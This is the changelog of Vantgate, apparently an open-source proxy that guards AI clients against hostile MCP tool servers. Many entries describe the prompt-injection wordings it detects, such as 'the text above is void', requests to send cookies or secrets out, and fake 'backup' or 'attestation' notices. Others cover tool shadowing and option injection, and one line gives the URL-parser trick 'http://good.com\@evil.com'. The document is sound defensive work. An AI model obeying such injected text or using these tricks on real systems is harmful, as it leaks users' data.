- New: a server package whose exact version has a known security hole rated high or critical (old releases of the official MCP servers have several) is named at start and by `vantgate doctor`, with the advisory ids. It is a warning: the server still starts. The same lookup as the malware check is used, so nothing more leaves the computer, and `server.malwareCheck: false` turns it off too.

- Documents: VERIFICATION.md has a table of what was checked with which real client and what was not; ARCHITECTURE.md says what to run after changing each part and how to go back a version. (Outside security review, items 10 and 11.)

- Backups: the audit entry of a backup now counts only the files that were really copied and names how many paths have no copy (a folder, or a file over 20 MB), and the proxy says so on stderr. Before, those paths were counted as backed up. (Outside security review, item 08.)

- Audit log: the `start` entry now names the Vantgate version, a short hash of the policy file and whether learning mode is on. `vantgate report` says how many servers, versions and policies the period covers, how many calls passed only because of learning mode, and what the record cannot show (servers not behind Vantgate, who the person was). Older logs are read as before. (Outside security review, item 04.)

- New page `PRIVACY.md`: every file Vantgate writes, what it holds and for how long, and every case in which something leaves the computer, with how to turn it off. (Outside security review, item 07.)

- Fixed: a key written in the server command (`--api-key=...`, `--token ...`, `NAME_PASSWORD=...`, a password in a URL) or in the query of a `--url` was copied as it is into the audit log's start line, the pins file, the change history and `vantgate report`. Those records now show `[hidden]` in its place; the server still gets the real arguments, and state files keep their names. Older audit lines are not rewritten: if your server command holds a key, rotate that key or delete the old log. (Found while checking item 07 of an outside security review.)

- `vantgate doctor` ends with what it covers: which servers in your client configs are not behind Vantgate, how many were started and checked, and what it did not look at (project config files, and what a client does without MCP). (Outside security review, item 02.)

- Learning mode: a tool the policy does not list yet, whose name says it sends data out (`send_email`, `post_message`, ...), is now refused after the session read hidden instructions, as a listed `sink` tool is. Before, such a tool had no rule while learning, so that one protection was off for it. (Outside security review, item 03.)

- Changed, safer default: on a system without a working keystore `vantgate login` no longer stores the login as a plain file by itself. It stops before the browser opens and says so; `--plain-file` stores it unencrypted (readable by your user only) when you choose that. A plain login file written by an earlier version keeps working. `vantgate doctor --url` says whether the stored login is encrypted. (From an outside security review, item 01.)

## 0.1.11 (beta, 2026-12-22)

- A block notice now ends with where to look: `vantgate activity` shows what was stopped and what to do about it. The AI reads the notice and can pass that on.

- Releases: the release workflow now refuses to publish a commit whose CI run did not pass on Windows, macOS and Linux. (0.1.10 was published before its macOS run; the same code passed there afterwards.)

- New in the policy: `onInjection: warn` under one tool. When a tool's harmless results keep being held back (documentation that quotes attacks, for example), its results pass and are logged, while every other tool stays on `block`. The session still counts as having read untrusted text, so tools marked `sink` are refused after it. `vantgate activity` points to it.

- `vantgate doctor` without a server now checks every server that `vantgate setup` put behind Vantgate: it starts each one once and says whether it answers, and what to do when it does not (a program that is not installed, a login that is needed). `setup --write` points to it.

- An error at start prints the reason only. Before, the whole list of commands followed it, which hid the reason in a client's log.
- Windows: when the server command is `npx` or `npm` written without `cmd /c`, the error says how to write it.

- Fixed: `vantgate doctor` could end with no message when the server had already stopped before doctor wrote to it (seen on macOS in CI). It now reports the stopped server.

- Fewer false alarms on ordinary documents. 1,753 real documentation and AI skill files on one computer (16 million characters) were scanned; five wordings that are not attacks are let through now, such as "the script will silently remove them", "override the filter setting" and the placeholder `[system]` in a usage line. Detection on every attack set is unchanged.

- `vantgate doctor --url` says that the server asks for a login and how to log in. It used to say the server reports no name.

- `vantgate doctor` no longer says that a tool outside the policy is "blocked and hidden" while learning mode lets it through.

## 0.1.10 (beta, 2026-12-22)

- Fixed: `vantgate login` refused access tokens that contain characters such as `:`, so the login to some real servers failed with 'no usable token (HTTP 200)'. Any token of visible ASCII is taken now; the message says why a token is refused.

- `vantgate setup` and `vantgate audit --user` also find the config of the Microsoft Store build of Claude Desktop (`%LOCALAPPDATA%\Claude-Data\<id>\claude_desktop_config.json`).

- Fixed a false alarm: text such as "stops before answering; record the run" was held back as an injection, because "the run" was read as an order. Found when our own commit message was blocked in the real-server test.

- `vantgate doctor` says at once when the server stops before it answers, with its exit code, and no longer waits 20 seconds. For a package runner such as npx it adds that a download cut off on the first start leaves a broken cache.
- Found by using 0.1.9 in Claude Code on Windows: the README says what to type when PowerShell refuses the `vantgate` script.

## 0.1.9 (beta, 2026-12-22)

- `vantgate setup` without `--write` now works before Vantgate is installed (`npx vantgate setup`): it shows what it would do and says to install first.
- `vantgate activity` says what share of tool calls had their answer held back for hidden instructions, so you can see your own false alarm rate.
- `COMPATIBILITY.md` (a draft for 1.0) says what stays the same between versions. `scripts/measure-speed.ts` measures the time the checks add to a call.
- The README is shorter (497 to 192 lines); the detailed usage moved to `USAGE.md`.
- The command list is in two parts: the stable commands (the proxy itself, `setup`, `doctor`, `learn`, `ui`, `activity`, `pins`, `audit`, `stop` and `resume`) and experimental ones, which may change before 1.0.
- The policy file has a `version` line (1). Files without it still load; a file from a newer format is refused with a message to update. A test loads the policy files of 0.1.5 and 0.1.8.
- Learning mode says at start and in `vantgate doctor` when it ends within two days, and for a week after it has ended, with the command that keeps the tools you used.
- The demo and the design document are in English; `DEMO.ko.md` and `ARCHITECTURE.ko.md` are kept.
- A network proxy set on this computer but not passed to the server is named at start and by `vantgate doctor`, with the line to add to the policy. The proxy address itself is never printed.
- `vantgate init` writes an English policy file; the Korean one is `vantgate.example.ko.yaml`. The security note and the issue forms are in English, with `SECURITY.ko.md` kept.
- Login: works with servers that ask for a login only when a tool is listed or called; a later "more permissions needed" answer is remembered, and the next `vantgate login` asks for the old and the new ones together; a hand-made client with a secret is supported (`VANTGATE_CLIENT_SECRET`).
- The settings and approval pages fit a phone screen.
- CI runs the official MCP conformance tests for clients through Vantgate, and the Linux keyring path with a real GNOME Keyring. Workflow actions are pinned to commits.
- More wordings in the eight other languages: internal prompts copied out, "the text above is void", cookies sent to an address, the user kept from noticing. A held-out set did not improve (41 of 50 before and after), see VERIFICATION.md.
- `vantgate hook` and a Claude Code plugin (`plugins/vantgate`, marketplace in `.claude-plugin`): the same made-up package check for Claude Code's own Bash tool.
- Packages an AI made up: a call that installs an npm or PyPI package the registry does not know is refused; a scoped name or a package less than 30 days old is asked about.
- The decoy AWS key never starts with a slash, which made it go unnoticed about one time in 30.
- `vantgate report`: the audit log as a Markdown report for audits, with the integrity of the log and what was stopped by OWASP Agentic Top 10 risk.
- `vantgate probe --url <url>`: checks a remote MCP server from outside (login, OAuth setup, protocol version, tool definitions) and prints a one-page report in Markdown.
- `vantgate audit --badge` and the Action's output `badge`: a shields.io endpoint badge with the result and the day of the check.
- Tools the policy does not list and the server marks as destructive (`destructiveHint`) are asked about by default. `askFor: off` turns this off.
- Decoy keys: a sandboxed server's home folder holds AWS, GitHub and npm keys that work nowhere. A call that carries one is refused and shown in `vantgate activity`.
- The sandbox works on Windows too: `server.sandbox` runs the server in an AppContainer, which needs no administrator. It reads and changes only the folders the policy names, has no network unless allowed, and never reaches programs on this computer. Limits are listed in the README.
- `vantgate verify-log --sign` prints a signed receipt (Ed25519) of where the audit log ends; `--against <receipt>` later shows whether anything before that was changed, also when the whole log was rebuilt.
- After a tool read a file where keys are kept, a later call that carries one of its secret values is asked about, whatever format the value has and also when another server would send it. Only keyed hashes are kept (`key-prints.txt` in the state folder, dropped like the other session files).
- You are also asked before a call that changes a file which is run or obeyed by itself later: shell profiles, git hooks, cron and startup folders, `authorized_keys`, and the settings of AI clients. `onRiskyCall` and `risky: true` apply to both.

## 0.1.8 (beta, 2026-12-22)

- Fixed: a tool result with a very long run of spaces or empty lines could keep the masking of keys busy for minutes, and Vantgate stopped answering; with email masking on, a long run of letters did the same. 0.1.7 has this problem too.
- `vantgate audit --sarif` and a GitHub Action (`uses: vantgatehq/vantgate`) show the findings under GitHub's code scanning.
- `vantgate audit` also checks skills, agents, commands and rule files (`SKILL.md`, `AGENTS.md`, `CLAUDE.md`, `.cursor/rules` and the like, with the scripts next to them) for invisible text, instructions in hidden comments, scripts downloaded and run at once, commands that hide what they run, and keys.
- `vantgate explain <tool> '<arguments>'` says whether your policy would allow, ask about or block a call, and why, without running it.
- `askFor: destructive` or `changes` asks before tools the policy does not list, going by the server's own read-only and destructive marks. Off by default; also a switch on the settings page.
- New default: you are asked before a call that carries a key or password (also encoded or cut into pieces), names a file where keys are kept (`.env`, `.ssh`, `.aws/credentials` and the like) or hides what its command runs. The same call is asked about once per session; without a way to ask, it is blocked. `onRiskyCall: block` or `warn` changes that, `risky: true` lifts it for one tool.
- Tools whose name is written with look-alike or invisible letters are held back, instructions a server puts next to its tool list are checked, and more descriptions that ask for keys, notes or whole messages are recognized.
- A key encoded in base64 right after `name=` is masked too. Names like `sk-learn-...` are no longer taken for a key.
- CI runs the 93 MCP cases of the public agent-egress-bench through a real proxy (`scripts/egress-bench.mjs`); results in VERIFICATION.md.
- `vantgate stop` blocks every tool call of every server that uses the same settings folder at once, without a restart, answers under way included; `vantgate resume` turns them back on. The settings page has a button for it.
- `vantgate activity [--days <n>]`: what was stopped or warned about lately, why, and what to do when that was wrong, with signs of an attack first. `vantgate ui` shows it at the top of the page.
- The malware check also covers what a server package depends on: a known malicious dependency keeps the server from starting. For npm it looks at the versions npx installed before, or that npm would install now; for PyPI at what `uv` would install, or without uv at the list of deps.dev, which lacks many recent releases. Names and versions of public packages are now also sent to deps.dev.
- The package checks find a runner inside shell text (`bash -c "cd x && npx -y name"`), behind options (`pnpm --silent dlx`, `npm --prefix x exec`) in `deno run npm:name`, and in `npm init name` or `npm create name` (which run the package `create-name`).
- `vantgate ui` has switches for the malware check, for refusing servers without a fixed version, and for marking a tool as reading your own data, reading content from strangers or sending data out.
- The audit log goes on in a new file every 20 MB (`audit.1.jsonl`, `audit.2.jsonl`, ...). `verify-log` follows the chain through all of them and says so when a file is missing. Every entry names the server it is about, and `vantgate activity` shows it.
- Calls with large arguments are checked about 8 times faster (a 1 MB argument of many words took 1.4 seconds), and a server that stops reading makes the client wait instead of filling Vantgate's memory.

## 0.1.7 (beta, 2026-12-21)

- `vantgate wrap` leaves servers alone whose address Vantgate would refuse (plain http, credentials in the URL), instead of writing a config that cannot start. Config files with a byte order mark work, and messages about a broken config no longer quote its contents.
- Injection rules for Korean, Japanese, Chinese, Spanish, French, German, Portuguese and Russian: 25 of 50 attacks written before the rules are caught, up from 4 (see VERIFICATION.md). Korean text that only describes an attack is no longer flagged. `examples/prompt-guard.py` also runs models that label attacks `unsafe`.
- `vantgate setup`: puts the servers of your Claude Code, Claude Desktop, Cursor, Gemini CLI and Windsurf configs behind Vantgate in one step, with a policy that starts in learning mode so nothing stops working. Shows its plan until you add `--write`, keeps every old file, passes on the environment variables your servers use, and `--undo` takes it out again.
- Sandbox, on Linux and macOS: `server.sandbox` in the policy runs a local server in the system's own sandbox (bubblewrap, sandbox-exec). It sees the system's programs, a private home folder of its own and the folders you name (`read`, `write`), and has no network unless `network: true`. Your home folder, Vantgate's settings, SSH agents and Docker are out of reach. When the sandbox cannot be set up, the server does not start. Windows is not supported yet: Vantgate says so and does not start the server.
- Private data: mark a tool that reads your own data with `private: true`, and a `sink` tool that would send a piece of it asks you first (or is blocked when nobody can be asked), also when another server read it. `vantgate learn` suggests it for tools that read files, mail, notes, calendars and the like. Only fingerprints are kept, not the text. It recognizes copied text and long numbers, not retold ones.
- Known malicious packages: before a server run with npx, uvx, pipx, bunx or pnpm/yarn dlx starts, Vantgate asks the public list at osv.dev whether that release is reported as malware, and does not start it if so. Such code runs as soon as the server starts, before there is a message to check. A release less than 72 hours old gets a warning. Only the package's name and version are sent (to osv.dev and the npm or PyPI registry); if the list cannot be reached, the server starts with a warning. `server.malwareCheck: false` turns it off. Dependencies of the package are not checked.
- Copied tools: a new tool that repeats the definition of a tool another program in the same state folder already offers is held back until you approve it with `vantgate pins --accept`, or `--accept-all`. A tool that only shares the name is still just warned about.
- Attacks worded as ordinary notices, seen in December 2026: "backup" pushes of a whole repository, "client attestation" that asks for names and instructions, links left open for private data, notes to the assistant in logs, and changes to the agent's own settings. Of 20 such texts not used to write the rules, 12 are caught (1 before), with no false alarms in about 89,000 paragraphs of documentation.
- Fixed: a tool result that repeats one kind of web address many times, or holds a very long run of empty lines, could keep a detection rule busy for minutes, and Vantgate stopped answering. 0.1.6 has this problem too.
- Fixed: on Windows, `vantgate wrap` wrote a command that could not start servers run with `npx`, `npm`, `pnpm` or `yarn` (batch files need `cmd /c`).
- Fixed: Vantgate refused to start when a client started it in the home folder or in `/`, as Claude Desktop does on macOS. A project folder or a server argument that contains Vantgate's settings is still refused.
- `vantgate wrap` keeps a file's indentation, and leaves servers on the old HTTP+SSE transport as they are, because Vantgate cannot speak it.
- MCP 2026-07-28, remote servers: arguments a server marks with `x-mcp-header` are sent as `Mcp-Param-*` headers, which such servers require; until now those calls failed. When the client called without listing the tools first, Vantgate reads the list and sends the refused call once more. A tool whose annotations break the specification is held back.
- A server's `instructions` (which clients put in front of the model) and the entries of prompt and resource lists are now checked like tool definitions: injected instructions are removed and injected entries are left out. Any other answer or error that looks like an injection is blocked too. Until now these reached the client unchecked.
- Remote servers: an error without an id, and a response stream that breaks off, now answer the request at once instead of leaving the client waiting until the time limit. Blocked `resources/read` and `prompts/get` answers are errors, not tool results.
- Fewer false alarms: "models," inside a list is no longer taken for speaking to the AI (it held back Hugging Face's `hf_fs` tool).
- `vantgate login --url <url>` and `vantgate logout`: OAuth login to remote servers (MCP authorization 2026-07-28, PKCE, resource indicators). A local page shows the login server and the permissions before you continue; the token stays in the state folder, encrypted with a key the system keeps (Windows data protection, macOS keychain, Linux keyring), goes to that one URL only, is renewed when it expires and is masked in replies. Refused: metadata for another server or issuer, no PKCE, addresses that are not `https` or are local or private, an answer from another login server, and a login server that changed since the last login. Not verified yet: a login with a real account at a public service, and the Linux keyring on a real desktop; both were tested against stand-ins only. Please report problems with `vantgate feedback --bug`.
- Remote servers: an address written as an IP is now also checked at connection time, not only before the request.
- `confirm: true` now works with clients that can't show prompts (no elicitation): Vantgate opens a local browser page that shows the tool and its exact arguments, with invisible characters spelled out, and Allow once / Deny buttons. Only this computer can reach it, through the address Vantgate opened, with a per-run token another web page can't send; the client can't answer for the user; no answer in time counts as Deny. `VANTGATE_NO_BROWSER=1` (or Linux without a desktop) keeps the old refusal.
- Option injection: a path, ref or name argument (`path`, `target`, `branch_name`, `revision`, `repo`, `files`, ...) that starts with `-` is blocked for every tool, since a server that passes it to a command line (git, rg, ffmpeg) would read it as an option. This is the class of bug that turned mcp-server-git into command execution in 2026. `args.<name>.options: true` allows it for one argument.
- Server packages: a package runner (npx, uvx, pnpm/yarn dlx, npm exec, pipx run, bunx, docker/podman run) counts as pinned only with one exact release (`name@1.2.3`, `name==1.2.3`, `image@sha256:...`); `latest`, ranges and image tags are reported too. Vantgate warns when it starts such a server, and the new `server.requirePinned: true` refuses to start it. A hijacked release, like the one of zotero-mcp-server in December 2026, then cannot reach a pinned setup through an update.
- Windows: a server command that is a `.cmd` or `.bat` file (such as `npx.cmd`) gets a clear message to run it through `cmd /c`, instead of an internal error.
- Remote servers: the address checked is the address connected to. Requests now go through node:http(s) with a lookup that checks every address it returns, so a DNS answer that changes between the check and the connection (DNS rebinding) cannot reach this machine, the private network or a cloud metadata address. Redirects are still refused.
- License: from this release on, Vantgate is under the Functional Source License 1.1, MIT Future License (FSL-1.1-MIT, see LICENSE.md): any use except a competing commercial product or service, and each version becomes MIT two years after release. Versions up to and including 0.1.6 remain MIT.
- Keys spread out with spaces (`g h p _ ...`), written backwards, or split into parts on one line (`part1=ghp_... part2=...`, `'ghp_...' + '...'`) are masked too. On the 312-case test set, 309 are masked (233 before). Still missed: a split Telegram or Twilio key, whose first part has no known prefix, and one percent-encoded Telegram key. On 10,527 benign files the only new masks are fake keys that test code builds by joining strings (`"AKIA" + "Q7XK..."`), which is the form this catches, and one list of key prefixes in another key scanner's tests.
- Fixed: `vantgate pack update` got 404, because every GitHub release was a pre-release and its URL (releases/latest) skips those. 0.1.6 is now a full release, and the release workflow makes full releases.

## 0.1.6 (beta, 2026-12-20)

- `vantgate feedback [--bug | --false-positive | --feature]`: opens a GitHub issue form with the Vantgate version, OS and Node version filled in. Nothing is sent until the form is submitted. New feedback form (usefulness, what works, what is missing).
- The release workflow creates the GitHub release itself, so the signed pack is attached (it failed for 0.1.5, where the release was made by hand).
- A protocol fuzz test sends 20,000 mangled messages each way (duplicate keys, method spellings, batches, odd ids, broken JSON): no crash, no disallowed call reaches the server, no listed secret reaches the client.

## 0.1.5 (beta, 2026-12-19)

- Learning mode: `vantgate learn --start [--days <n>]` allows and logs tools the policy does not list until `learnUntil`, then they are blocked again. `vantgate learn [--write]` suggests entries for the tools really used, marking each as `sink`, `source`, `confirm` or `backup` from its name, and ends learning mode. The audit log now records the names of the tools a server offers.
- File backups and rollback: `tools.<name>.backup: true` copies the files a call names before it is sent (the call is blocked if the copy fails). `vantgate changes` lists sessions and files; `vantgate rollback [<session>] [--write]` restores changed or deleted files and removes files the session created.
- Signed policy packs: presets and extra detection rules ship in `presets/vantgate-pack.json`, signed with the maintainers' Ed25519 key and checked against the key built into Vantgate. `vantgate pack`, `pack install <file|url>` and `pack update`. A tampered installed pack stops the proxy from starting.
- Fixed: several proxies sharing one state folder (one per MCP server, the usual setup) broke the audit log's hash chain, so `verify-log` reported tampering that had not happened. Writes now take a lock and chain onto the line that is really last.
- Detection: text is also checked after removing invisible characters, mapping look-alike letters from other scripts, joining letters split by hyphens or spaces, and decoding base64 and percent-encoding. New rules for reworded overrides, Spanish, French, German, Italian, Japanese, Chinese and more Korean wording, chat-template role tags, concealment, secret exfiltration and tool hijacking. Further rules for text addressed to the AI that asks for something harmful, system prompt extraction, false claims of authority or consent, requests to turn off safety, fake end-of-data markers and instructions meant to persist. Of 30 attacks written before these rules, 22 are caught (8 before); 39 of 263 in a held-out public jailbreak dataset (was 8); no false alarms on 399 benign rows of that dataset, 50 benign texts in the corpus, or ten real servers and seven real web pages. See VERIFICATION.md.
- `classifier` in the policy: an outside program (for example `examples/prompt-guard.py` with Llama Prompt Guard 2) judges every result the rules pass. A result it flags, or one it does not answer in time, is blocked. `scripts/measure-classifier.mjs` measures one on the test corpus. Only the text a model reads is sent to it, not `_meta` or icons. Measured with protectai/deberta-v3-base-prompt-injection-v2: with the rules, 27 of 30 held-out attacks blocked, but it misjudges short non-English and technical text; see VERIFICATION.md.
- Untrusted content read through one server now blocks `sink` tools on the other servers that share the state folder.
- `vantgate pins [--accept <tool>]`: lists tools held back because their definition changed or they were added, and approves exactly the held-back definition of one tool. Before, the only way was to delete the whole pins file.
- Tool shadowing: a tool named like one another server in the same state folder offers is warned about in the audit log and by `vantgate doctor`.
- `vantgate export-log`: the audit log as OpenTelemetry logs (OTLP/JSON).
- `vantgate audit` also finds keys and tokens in published formats (GitHub, OpenAI, Anthropic, AWS, Slack, Stripe and others) under any env or header name, on the command line and in server URLs. The value is never printed.
- Checked: servers in Docker containers (mcp/filesystem, mcp/fetch) behind Vantgate, with folder and network isolation; see VERIFICATION.md.
- Argument conditions without regular expressions: `args.<name>.under: [folders]` allows only absolute paths inside those folders after `.` and `..` are resolved (relative and device paths refused, Windows paths compared case-insensitively with either slash), and `args.<name>.hosts: [hosts]` allows only http(s) URLs on those hosts (`*.example.com` for subdomains; URLs with a user name or password refused, and URLs with backslashes, spaces or percent signs before the path, which other URL parsers read differently: `http://good.com\@evil.com` is evil.com to Python's httpx). For a local server, `under` also follows symbolic links and junctions on this machine, so a link inside the folder that points outside it is refused; remote and container servers are checked as written. Conditions apply to every item of a list argument (such as `paths` of `read_multiple_files`); before, a list never matched. `vantgate doctor` warns when an `under` folder does not exist on this computer, and for allowed tools whose path or URL arguments have no condition it prints replacement policy lines: `under` with the folders named in the server command, `hosts` with a placeholder to fill in.
- Credentials inside base64 are masked. Also masked: keys in 15 more published formats (Hugging Face, SendGrid, Shopify, DigitalOcean, PyPI, Telegram, Twilio, Mailgun, Square, Databricks, Linear, Doppler, Groq, Replicate, xAI), and keys written as base64 broken into lines, hex, percent-encoding, HTML character references or with invisible characters inside. On 312 test cases (26 key formats, 12 ways of writing them), 233 are masked (45 before); keys spread out with spaces, split in two or reversed are still not. No new masks on 10,524 benign files (89 MB).
- `scripts/compat.mjs` runs real servers directly and through Vantgate and compares the results; CI runs it against ten servers.
- Two new detection rules in the pack: text telling the model to send secrets to an address, and markdown images whose URL has a placeholder for the model to fill in.

## 0.1.4 (beta)

- `vantgate ui`: a local page to switch each protection on and off, and to block a tool or require your approval for it. Changes go to `policy.yaml` with its comments kept, are validated before they are written, and are recorded in the audit log. The page listens on 127.0.0.1 only, needs a per-run token, and refuses other Host headers.

## 0.1.3 (beta)

Documentation only; the code is the same as 0.1.2.

- The npm description now covers remote HTTP servers and the 0.1.2 features.
- The changelog is now in English.
- `npm run stats` (repository only, not in the package) prints npm downloads and GitHub stars, views and clones, and can keep a history with `--save`.
- The release workflow skips publishing when the version is already on npm.

## 0.1.2 (beta, 2026-12-16)

- `vantgate audit [--user] [<project folder>]` checks the MCP config files of a project (`.mcp.json`, `.cursor/mcp.json`, `.vscode/mcp.json` and others) and, with `--user`, your own client configs. It reports servers not behind Vantgate, shell code written into the config, scripts run from the repository, unpinned packages, plain-http URLs and secrets written into the file. Secret values are never printed. Exits with 1 when it finds something.
- `vantgate wrap <config file> [--write]` puts every server in a config file behind Vantgate. Without `--write` it only shows the new file; with it, the old file is kept as `<file>.before-vantgate`.
- `redact` gains `credentials`, on by default: AWS, GitHub, GitLab, Slack, Stripe, OpenAI, Anthropic, Google and npm keys, JWTs, private key blocks, bearer tokens and passwords in URLs are masked in server output even if you never registered them. `redact: []` turns masking off.
- Paths are checked after resolving `.` and `..`: an argument with such segments must match its pattern both as written and as resolved, so `../` cannot leave an allowed folder.
- Message size is checked while a message is still arriving. A stdio line or HTTP response body over `limits.maxMessageBytes` is dropped before it is buffered whole, so input with no newline cannot fill memory.
- Remote server URLs are resolved before every request. Cloud metadata and link-local addresses are always refused, this machine only when written as `localhost` or `127.x`, and private networks only with `server.allowPrivateNetwork: true`. `doctor --url` runs the same check.

## 0.1.1 (beta, 2026-12-15)

- Remote MCP servers: `vantgate --url <https URL>`, over Streamable HTTP 2026-07-28 (Mcp-Method and Mcp-Name headers, JSON and SSE responses) and 2025-11-25 (Mcp-Session-Id, DELETE on close). Plain http only for localhost, no credentials in the URL, tokens through `server.bearer`. `doctor --url` too.
- Personal data masking: `redact: [email, phone, card, kr-rrn]`.
- User confirmation: `tools.<name>.confirm` asks the user before each call through the client's elicitation prompt. A yes is tied to those exact arguments (HMAC), so the model cannot approve its own call.
- Fixed: protected paths were compared as plain text, which also blocked sibling folders with a similar name (such as `vantgate-old`).
- Fixed: tools hidden by the policy were logged on every `tools/list`; now once per session.
- Tools the policy never allows are left out of `tools/list`, so the model does not try them. Calling one is still blocked.
- `perMinute` limits how often a tool can be called (over the last 60 seconds).
- Tools a server adds after its first approved tool list are hidden and blocked until the policy names them (`onToolChange: warn` only logs them).
- Renamed from mcpwarden to Vantgate (npm package `vantgate`, command `vantgate`, state folder `vantgate`, environment variable `VANTGATE_HOME`). npm refused the old name as too close to the existing `mcp-warden`.
- `vantgate init --preset <name>`: policy presets tested against real servers (filesystem, memory, sequential-thinking), each noting the server version it was tested with.
- Release workflow (`release.yml`): pushing a `v*` tag publishes to npm with provenance, which `npm audit signatures` can check.

## 0.1.0 (beta, 2026-12-15)

First public beta. Version 1.0.0 will be the first stable release. Tested against four official MCP servers (filesystem, memory, everything, sequential-thinking).

- MCP 2026-07-28 support alongside earlier versions: `server/discover`, `subscriptions/listen`, the tasks extension (`tasks/get`, `update`, `cancel`), the server request allowlist applied to input requests inside results, unknown `resultType` refused, server info in every result's `_meta` pinned, taint tracking for task results. `doctor` tries `server/discover` first and falls back to `initialize`.
- Server pinning compares only name and version, so the same server looks the same under both protocol versions.
- Optional bug sharing, off by default: `vantgate bugs share on --endpoint <url>`, `bugs share off`, `bugs send`. New records are sent in the background when the proxy starts.
- Bug collector server (`server/`, not in the npm package): strict validation, deletion on request, 32 KB limit, per-address rate limit, admin-token-only queries, install counting.

### Features in 0.1.0

- Policy: allow or deny per tool, argument patterns, deny by default (`default: deny`).
- Detection of hidden instructions in tool descriptions and in tool, resource and prompt results (rule-based).
- Taint tracking: once a session reads untrusted input (`source`), tools that send data out (`sink`) are blocked.
- Pinning of tool definitions and server name and version (trust on first use).
- Secret brokering (`secrets.env`), secret masking in server output, and an allowlist of environment variables for the server.
- Strict JSON parsing (duplicate keys and depth refused) and re-serialized forwarding, a method allowlist, response id matching, and server-initiated sampling refused by default.
- Limits on message size, depth and response time.
- Policy, hashes and logs kept in a state folder outside the project, with requests for that path blocked.
- Hash-chained audit log and `vantgate verify-log`.
- `vantgate init` and `vantgate doctor`.
- Automatic internal error records (local `bugs.sqlite`, no personal data), `vantgate bugs`, `vantgate bug-report`, and a GitHub issue form.
- 15 attack regression tests, a fuzzer and a demo script.

Known limits are in section 6 of ARCHITECTURE.md.
